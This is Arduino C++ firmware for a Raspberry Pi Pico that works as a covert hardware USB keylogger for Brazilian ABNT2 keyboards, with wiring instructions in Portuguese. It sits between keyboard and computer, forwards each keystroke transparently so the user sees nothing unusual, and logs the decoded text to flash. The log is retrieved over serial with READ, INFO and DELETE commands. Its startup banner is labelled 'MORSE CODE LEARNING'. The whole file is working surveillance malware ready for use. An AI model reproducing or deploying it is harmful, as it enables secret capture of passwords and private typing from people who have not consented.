
/*
keylogger funcionando perfeitamente para teclado ABNT2 para visualizar o que foi gravado abra qq programa serial(ex: putty) a 115200 e digite info: verifiqua o tamanho do arquivo typing.log, delete: apaga o arquivo typing.log, read: lê o arquivo typing.log.
pino 40 do pico -> fio vermelho do usb otg, pino 38 -> fio preto, pino 21 -> fio verde D+, pino 22 -> fio branco D-
 */

#include <Arduino.h>
#include <LittleFS.h>
#include <string.h>
#include <ctype.h>
#include "usbh_helper.h"

// ==========================================
// USB HID DEVICE
// ==========================================

uint8_t const desc_hid_report[] = {
  TUD_HID_REPORT_DESC_KEYBOARD()
};

Adafruit_USBD_HID usb_hid(
  desc_hid_report,
  sizeof(desc_hid_report),
  HID_ITF_PROTOCOL_KEYBOARD,
  2,
  false
);

// ==========================================
// LITTLEFS STATUS
// ==========================================

bool filesystemReady = false;

// ==========================================
// KEYBOARD QUEUE
// ==========================================

const uint16_t QUEUE_SIZE = 512;

char keyQueue[QUEUE_SIZE];

volatile uint16_t queueHead = 0;
volatile uint16_t queueTail = 0;
volatile bool queueOverflow = false;

bool queuePush(char c) {

  uint16_t head =
    __atomic_load_n(&queueHead, __ATOMIC_RELAXED);

  uint16_t next = (head + 1) % QUEUE_SIZE;

  uint16_t tail =
    __atomic_load_n(&queueTail, __ATOMIC_ACQUIRE);

  if (next == tail) {
    __atomic_store_n(&queueOverflow, true, __ATOMIC_RELEASE);
    return false;
  }

  keyQueue[head] = c;

  __atomic_store_n(&queueHead, next, __ATOMIC_RELEASE);

  return true;
}

bool queuePop(char &c) {

  uint16_t tail =
    __atomic_load_n(&queueTail, __ATOMIC_RELAXED);

  uint16_t head =
    __atomic_load_n(&queueHead, __ATOMIC_ACQUIRE);

  if (tail == head) return false;

  c = keyQueue[tail];

  uint16_t next = (tail + 1) % QUEUE_SIZE;

  __atomic_store_n(&queueTail, next, __ATOMIC_RELEASE);

  return true;
}

// ==========================================
// ABNT2 KEYBOARD CONVERSION
// UTF-8 OUTPUT
// ==========================================

bool capsLock = false;
bool capsLockDown = false;

enum DeadAccent {
  DEAD_NONE,
  DEAD_ACUTE,
  DEAD_GRAVE,
  DEAD_TILDE,
  DEAD_CIRCUMFLEX,
  DEAD_DIAERESIS
};

DeadAccent pendingAccent = DEAD_NONE;

// Explicit prototypes (Arduino IDE compatibility)
const char* accentSpacing(int accent);
const char* composeAccent(int accent, char c);

size_t convertKey(
  uint8_t key,
  uint8_t modifier,
  char* out
);

// ==========================================
// DEAD KEY COMPOSITION
// ==========================================

const char* accentSpacing(int accent) {

  switch (accent) {

    case DEAD_ACUTE:
      return "\xC2\xB4";

    case DEAD_GRAVE:
      return "`";

    case DEAD_TILDE:
      return "~";

    case DEAD_CIRCUMFLEX:
      return "^";

    case DEAD_DIAERESIS:
      return "\xC2\xA8";

    default:
      return "";
  }
}

const char* composeAccent(int accent, char c) {

  switch (accent) {

    // ACUTE
    case DEAD_ACUTE:

      switch (c) {
        case 'a': return "\xC3\xA1";
        case 'e': return "\xC3\xA9";
        case 'i': return "\xC3\xAD";
        case 'o': return "\xC3\xB3";
        case 'u': return "\xC3\xBA";

        case 'A': return "\xC3\x81";
        case 'E': return "\xC3\x89";
        case 'I': return "\xC3\x8D";
        case 'O': return "\xC3\x93";
        case 'U': return "\xC3\x9A";
      }

      break;

    // GRAVE
    case DEAD_GRAVE:

      switch (c) {
        case 'a': return "\xC3\xA0";
        case 'e': return "\xC3\xA8";
        case 'i': return "\xC3\xAC";
        case 'o': return "\xC3\xB2";
        case 'u': return "\xC3\xB9";

        case 'A': return "\xC3\x80";
        case 'E': return "\xC3\x88";
        case 'I': return "\xC3\x8C";
        case 'O': return "\xC3\x92";
        case 'U': return "\xC3\x99";
      }

      break;

    // TILDE
    case DEAD_TILDE:

      switch (c) {
        case 'a': return "\xC3\xA3";
        case 'o': return "\xC3\xB5";

        case 'A': return "\xC3\x83";
        case 'O': return "\xC3\x95";
      }

      break;

    // CIRCUMFLEX
    case DEAD_CIRCUMFLEX:

      switch (c) {
        case 'a': return "\xC3\xA2";
        case 'e': return "\xC3\xAA";
        case 'i': return "\xC3\xAE";
        case 'o': return "\xC3\xB4";
        case 'u': return "\xC3\xBB";

        case 'A': return "\xC3\x82";
        case 'E': return "\xC3\x8A";
        case 'I': return "\xC3\x8E";
        case 'O': return "\xC3\x94";
        case 'U': return "\xC3\x9B";
      }

      break;

    // DIAERESIS
    case DEAD_DIAERESIS:

      switch (c) {
        case 'a': return "\xC3\xA4";
        case 'e': return "\xC3\xAB";
        case 'i': return "\xC3\xAF";
        case 'o': return "\xC3\xB6";
        case 'u': return "\xC3\xBC";

        case 'A': return "\xC3\x84";
        case 'E': return "\xC3\x8B";
        case 'I': return "\xC3\x8F";
        case 'O': return "\xC3\x96";
        case 'U': return "\xC3\x9C";
      }

      break;
  }

  return nullptr;
}

// ==========================================
// ABNT2 CONVERSION
// ==========================================

size_t convertKey(
  uint8_t key,
  uint8_t modifier,
  char* out
) {

  bool shift = modifier & 0x22;
  bool altgr = modifier & 0x40;

  char c = 0;

  // LETTERS
  if (key >= 0x04 && key <= 0x1D) {

    bool upper = shift ^ capsLock;

    c = 'a' + (key - 0x04);

    if (upper) c -= 32;

    if (altgr) {

      if (key == 0x14) c = '/';

      else if (key == 0x1A) c = '?';

      else if (key == 0x08) {
        strcpy(out, "\xE2\x82\xAC");
        return 3;
      }

      else if (key == 0x15) {
        strcpy(out, "\xC2\xAE");
        return 2;
      }
    }
  }

  // NUMBERS
  else if (key >= 0x1E && key <= 0x27) {

    const char normal[] = "1234567890";
    const char shifted[] = "!@#$%^&*()";

    uint8_t index = key - 0x1E;

    if (altgr) {

      switch (key) {

        case 0x1F:
          strcpy(out, "\xC2\xB2");
          return 2;

        case 0x20:
          strcpy(out, "\xC2\xB3");
          return 2;

        case 0x21:
          strcpy(out, "\xC2\xA3");
          return 2;

        case 0x22:
          strcpy(out, "\xC2\xA2");
          return 2;

        case 0x23:
          strcpy(out, "\xC2\xAC");
          return 2;
      }
    }

    if (key == 0x23 && shift) {
      pendingAccent = DEAD_DIAERESIS;
      return 0;
    }

    c = shift ? shifted[index] : normal[index];
  }

  // SPECIAL KEYS
  else {

    switch (key) {

      case 0x28:
        c = '\n';
        break;

      case 0x2A:
        c = '\b';
        break;

      case 0x2B:
        c = '\t';
        break;

      case 0x2C:
        c = ' ';
        break;

      case 0x2D:
        c = shift ? '_' : '-';
        break;

      case 0x2E:

        if (altgr) {
          strcpy(out, "\xC2\xA7");
          return 2;
        }

        c = shift ? '+' : '=';
        break;

      // ACUTE / GRAVE
      case 0x2F:

        if (pendingAccent != DEAD_NONE) {
          strcpy(out, accentSpacing(pendingAccent));
        }

        pendingAccent =
          shift ? DEAD_GRAVE : DEAD_ACUTE;

        return 0;

      case 0x30:
        c = shift ? '{' : '[';
        break;

      case 0x31:
        c = shift ? '}' : ']';
        break;

      case 0x32:
        c = shift ? '|' : '\\';
        break;

      // CEDILLA
      case 0x33:

        strcpy(out,
          shift ? "\xC3\x87" : "\xC3\xA7");

        return 2;

      // TILDE / CIRCUMFLEX
      case 0x34:

        if (pendingAccent != DEAD_NONE) {
          strcpy(out, accentSpacing(pendingAccent));
        }

        pendingAccent =
          shift ? DEAD_CIRCUMFLEX : DEAD_TILDE;

        return 0;

      case 0x35:
        c = shift ? '"' : '\'';
        break;

      case 0x36:
        c = shift ? '<' : ',';
        break;

      case 0x37:
        c = shift ? '>' : '.';
        break;

      case 0x38:
        c = shift ? ':' : ';';
        break;

      // ABNT2 QUESTION MARK KEY
      case 0x87:

        if (altgr) {
          strcpy(out, shift ? "\xC2\xBF" : "\xC2\xB0");
          return 2;
        }

        c = shift ? '?' : '/';
        break;

      default:
        return 0;
    }
  }

  // APPLY PENDING ACCENT
  if (pendingAccent != DEAD_NONE) {

    if (c == ' ') {

      strcpy(out, accentSpacing(pendingAccent));

      size_t length = strlen(out);

      pendingAccent = DEAD_NONE;

      return length;
    }

    if (c == '\n' || c == '\b' || c == '\t') {

      strcpy(out, accentSpacing(pendingAccent));

      size_t length = strlen(out);

      out[length] = c;
      out[length + 1] = '\0';

      pendingAccent = DEAD_NONE;

      return length + 1;
    }

    const char* composed =
      composeAccent((int)pendingAccent, c);

    if (composed != nullptr) {

      strcpy(out, composed);

      pendingAccent = DEAD_NONE;

      return strlen(out);
    }

    strcpy(out, accentSpacing(pendingAccent));

    size_t length = strlen(out);

    out[length] = c;
    out[length + 1] = '\0';

    pendingAccent = DEAD_NONE;

    return length + 1;
  }

  if (c == 0) return 0;

  out[0] = c;
  out[1] = '\0';

  return 1;
}

// ==========================================
// LINE BUFFER
// ==========================================

char lineBuffer[256];
size_t lineLength = 0;

// ==========================================
// SAVE LINE
// ==========================================

void saveLine() {

  if (!filesystemReady) {
    Serial.println("LittleFS is not mounted!");
    lineLength = 0;
    lineBuffer[0] = '\0';
    return;
  }

  File file = LittleFS.open("/typing.log", "a");

  if (!file) {
    Serial.println("File write error!");
  }
  else {

    file.write(
      (const uint8_t*)lineBuffer,
      lineLength
    );

    file.println();
    file.close();

    Serial.print("Saved: ");
    Serial.println(lineBuffer);
  }

  lineLength = 0;
  lineBuffer[0] = '\0';
}

// ==========================================
// PROCESS KEYBOARD QUEUE
// ==========================================

void processLogger() {

  char c;

  while (queuePop(c)) {

    if (c == '\n') {
      saveLine();
      continue;
    }

    if (c == '\b') {

      if (lineLength > 0) {

        lineLength--;

        while (
          lineLength > 0 &&
          ((uint8_t)lineBuffer[lineLength] & 0xC0) == 0x80
        ) {
          lineLength--;
        }

        lineBuffer[lineLength] = '\0';
      }

      continue;
    }

    if (lineLength < sizeof(lineBuffer) - 1) {

      lineBuffer[lineLength++] = c;
      lineBuffer[lineLength] = '\0';
    }
  }

  if (__atomic_exchange_n(
        &queueOverflow, false, __ATOMIC_ACQ_REL
      )) {

    Serial.println("WARNING: keyboard queue overflow!");
  }
}

// ==========================================
// READ FILE
// ==========================================

void readFile() {

  if (!filesystemReady) {
    Serial.println("LittleFS is not mounted!");
    return;
  }

  File file = LittleFS.open("/typing.log", "r");

  if (!file) {
    Serial.println("typing.log does not exist yet.");
    return;
  }

  Serial.println();
  Serial.println("===== TYPING.LOG =====");

  while (file.available()) {
    Serial.write(file.read());
  }

  file.close();

  Serial.println();
  Serial.println("===== END OF FILE =====");
}

// ==========================================
// DELETE / CLEAR FILE
// ==========================================

void deleteFile() {

  if (!filesystemReady) {
    Serial.println("LittleFS is not mounted!");
    return;
  }

  File file = LittleFS.open("/typing.log", "w");

  if (!file) {
    Serial.println("Error clearing typing.log!");
    return;
  }

  file.close();

  lineLength = 0;
  lineBuffer[0] = '\0';

  pendingAccent = DEAD_NONE;

  __atomic_store_n(
    &queueTail,
    __atomic_load_n(&queueHead, __ATOMIC_ACQUIRE),
    __ATOMIC_RELEASE
  );

  Serial.println("typing.log cleared successfully!");
}

// ==========================================
// FILESYSTEM INFO
// ==========================================

void filesystemInfo() {

  Serial.println();
  Serial.println("===== LITTLEFS INFO =====");

  if (!filesystemReady) {
    Serial.println("LittleFS is not mounted.");
    Serial.println("=========================");
    return;
  }

  File file = LittleFS.open("/typing.log", "r");

  if (file) {

    Serial.print("typing.log size: ");
    Serial.print(file.size());
    Serial.println(" bytes");

    file.close();
  }
  else {
    Serial.println("typing.log does not exist yet.");
  }

  Serial.println("=========================");
}

// ==========================================
// SERIAL COMMANDS
// ==========================================

char commandBuffer[32];
size_t commandLength = 0;

void executeCommand() {

  commandBuffer[commandLength] = '\0';

  for (size_t i = 0; i < commandLength; i++) {
    commandBuffer[i] =
      toupper((unsigned char)commandBuffer[i]);
  }

  char *command = commandBuffer;

  while (*command == ' ') {
    command++;
  }

  if (strcmp(command, "READ") == 0) {
    readFile();
  }
  else if (strcmp(command, "INFO") == 0) {
    filesystemInfo();
  }
  else if (strcmp(command, "DELETE") == 0) {
    deleteFile();
  }
  else if (strlen(command) > 0) {
    Serial.println("Unknown command.");
    Serial.println("Commands: READ, INFO, DELETE");
  }

  commandLength = 0;
}

// ==========================================
// PROCESS SERIAL INPUT
// ACCEPT CR, LF AND CRLF
// ==========================================

void processSerial() {

  while (Serial.available()) {

    char c = Serial.read();

    if (c == '\r' || c == '\n') {

      if (commandLength > 0) {
        executeCommand();
      }

      continue;
    }

    if (commandLength < sizeof(commandBuffer) - 1) {
      commandBuffer[commandLength++] = c;
    }
  }
}

// ==========================================
// SETUP - CORE 0
// ==========================================

void setup() {

  Serial.begin(115200);

  usb_hid.begin();

  Serial.println();
  Serial.println("Initializing LittleFS...");

  filesystemReady = LittleFS.begin();

  if (filesystemReady) {
    Serial.println("LittleFS initialized OK!");
  }
  else {
    Serial.println("LittleFS initialization ERROR!");
    Serial.println("Check Arduino IDE Flash Size settings.");
  }

  Serial.println();
  Serial.println("MORSE CODE LEARNING");
  Serial.println("USB Keyboard Logger - ABNT2");
  Serial.println();

  Serial.println("Commands:");
  Serial.println("READ   - Display typing.log");
  Serial.println("INFO   - Filesystem information");
  Serial.println("DELETE - Clear typing.log");

  Serial.println();
  Serial.println("Keyboard layout: ABNT2");
  Serial.println("System ready.");
}

// ==========================================
// LOOP - CORE 0
// ==========================================

void loop() {

  processLogger();
  processSerial();
}

// ==========================================
// CORE 1 - USB HOST
// ==========================================

void setup1() {

  rp2040_configure_pio_usb();

  USBHost.begin(1);
}

void loop1() {

  USBHost.task();
}

// ==========================================
// USB HOST CALLBACKS
// ==========================================

extern "C" {

void tuh_hid_mount_cb(
  uint8_t dev_addr,
  uint8_t instance,
  uint8_t const *desc_report,
  uint16_t desc_len
) {

  (void) desc_report;
  (void) desc_len;

  uint16_t vid, pid;

  tuh_vid_pid_get(dev_addr, &vid, &pid);

  Serial.printf(
    "HID mounted: VID=%04x PID=%04x\n",
    vid, pid
  );

  uint8_t protocol =
    tuh_hid_interface_protocol(dev_addr, instance);

  if (protocol == HID_ITF_PROTOCOL_KEYBOARD) {

    Serial.println("USB Keyboard detected!");

    tuh_hid_receive_report(dev_addr, instance);
  }
}

void tuh_hid_umount_cb(
  uint8_t dev_addr,
  uint8_t instance
) {

  (void) dev_addr;
  (void) instance;

  Serial.println("Keyboard disconnected");
}

void tuh_hid_report_received_cb(
  uint8_t dev_addr,
  uint8_t instance,
  uint8_t const *report,
  uint16_t len
) {

  if (len == 8) {

    hid_keyboard_report_t original_report;

    memcpy(
      &original_report,
      report,
      sizeof(original_report)
    );

    // CAPS LOCK
    bool capsPressed = false;

    for (int i = 0; i < 6; i++) {

      if (original_report.keycode[i] == 0x39) {
        capsPressed = true;
      }
    }

    if (capsPressed && !capsLockDown) {
      capsLock = !capsLock;
    }

    capsLockDown = capsPressed;

    // Detect newly pressed keys
    static uint8_t previousKeys[6] = {0};

    for (int i = 0; i < 6; i++) {

      uint8_t key = original_report.keycode[i];

      if (key == 0 || key == 0x39) {
        continue;
      }

      bool alreadyPressed = false;

      for (int j = 0; j < 6; j++) {

        if (previousKeys[j] == key) {
          alreadyPressed = true;
          break;
        }
      }

      if (!alreadyPressed) {

        char output[8] = {0};

        size_t length = convertKey(
          key,
          original_report.modifier,
          output
        );

        for (size_t j = 0; j < length; j++) {
          queuePush(output[j]);
        }
      }
    }

    for (int i = 0; i < 6; i++) {
      previousKeys[i] = original_report.keycode[i];
    }

    // Forward original keyboard report
    while (!usb_hid.ready()) {
      yield();
    }

    usb_hid.sendReport(
      0,
      &original_report,
      sizeof(original_report)
    );
  }

  if (!tuh_hid_receive_report(dev_addr, instance)) {
    Serial.println("Error receiving keyboard report");
  }
}

}
